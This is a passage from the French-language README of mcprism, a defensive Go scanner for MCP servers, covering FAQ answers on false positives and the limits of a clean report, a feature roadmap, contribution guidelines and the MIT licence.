Ceux-ci tournent sur Python ou Node et se concentrent sur la configuration ou l'empoisonnement. mcprism est un binaire Go unique, modélise les combinaisons de capacités, applique une politique sous forme de code et émet JUnit, CycloneDX et CSV en plus du SARIF. Voir le [tableau comparatif](#comparaison).

**Un constat est un faux positif dans mon installation. Que faire ?**
Corrigez le problème sous-jacent si possible, ou supprimez-le avec une raison et une expiration. Les éléments supprimés restent visibles et expirent seuls. Voir [docs/POLICIES.md](../POLICIES.md).

**Un rapport propre signifie-t-il que le serveur est sûr ?**
Non. mcprism signale les risques connus et observables. Il ne peut pas prouver qu'un serveur est sûr, donc n'exécutez que des serveurs de confiance.

## Feuille de route

- [ ] Plus de règles et moins de faux positifs au fil de l'évolution de la spécification MCP
- [x] Analyse des registres / places de marché MCP
- [x] Vérifications regex personnalisées dans les fichiers de politique
- [x] Hook pre-commit
- [x] Intégration GitHub Actions et sortie SARIF
- [x] Extension VS Code pour l'analyse des espaces de travail
- [x] Intégration à l'éditeur JetBrains
- [x] Paquet Scoop
- [x] Paquet WinGet
- [x] Formule Homebrew
- [x] Paquet Nix
- [x] SAST Rust pour les outils `rmcp`
- [x] Prise en charge SAST initiale des méthodes `[McpServerTool]` du SDK officiel C#
- [x] Suivi inter-fichiers des helpers C# résolus sans ambiguïté via des appels de types concrets
- [x] Callbacks `server.addTool` du SDK Kotlin et chaînes de helpers bornées dans le fichier et via les imports
- [x] Analyse SAST initiale des handlers d'outils du SDK Swift avec `withMethodHandler(CallTool.self)`
- [x] Suivi inter-fichiers des helpers de premier niveau uniques dans les cibles Swift Package Manager
- [ ] Étendre l’analyse des flux de données aux appels dynamiques, aux valeurs de retour et aux graphes d’objets complexes ; le suivi actuel entre fichiers et fonctions auxiliaires reste limité et dépend du langage. [Détails](../SAST.md)
- [ ] Wrapper de sandbox intégré pour les sondes en direct

## Contribuer

Les issues et PR sont bienvenues. Une bonne contribution de règle est un contrôle à signal fort, déterministe et à faible taux de faux positifs : ajoutez-le sous `internal/rules`, mappez-le à un risque OWASP MCP et incluez un test. La structure du code est dans [docs/ARCHITECTURE.md](../ARCHITECTURE.md). Lancez `go vet ./... && go test ./...` avant d'ouvrir une PR.

Pour poser une question ou partager votre expérience, utilisez les [discussions GitHub](https://github.com/HUA503/mcprism/discussions).

## Licence

[MIT](../../LICENSE) © mcprism contributors.

mcprism est un outil défensif. Il signale les risques ; il ne prouve pas qu'un serveur est sûr, et un rapport propre n'est pas une raison de faire confiance à un serveur que vous ne comprenez pas.

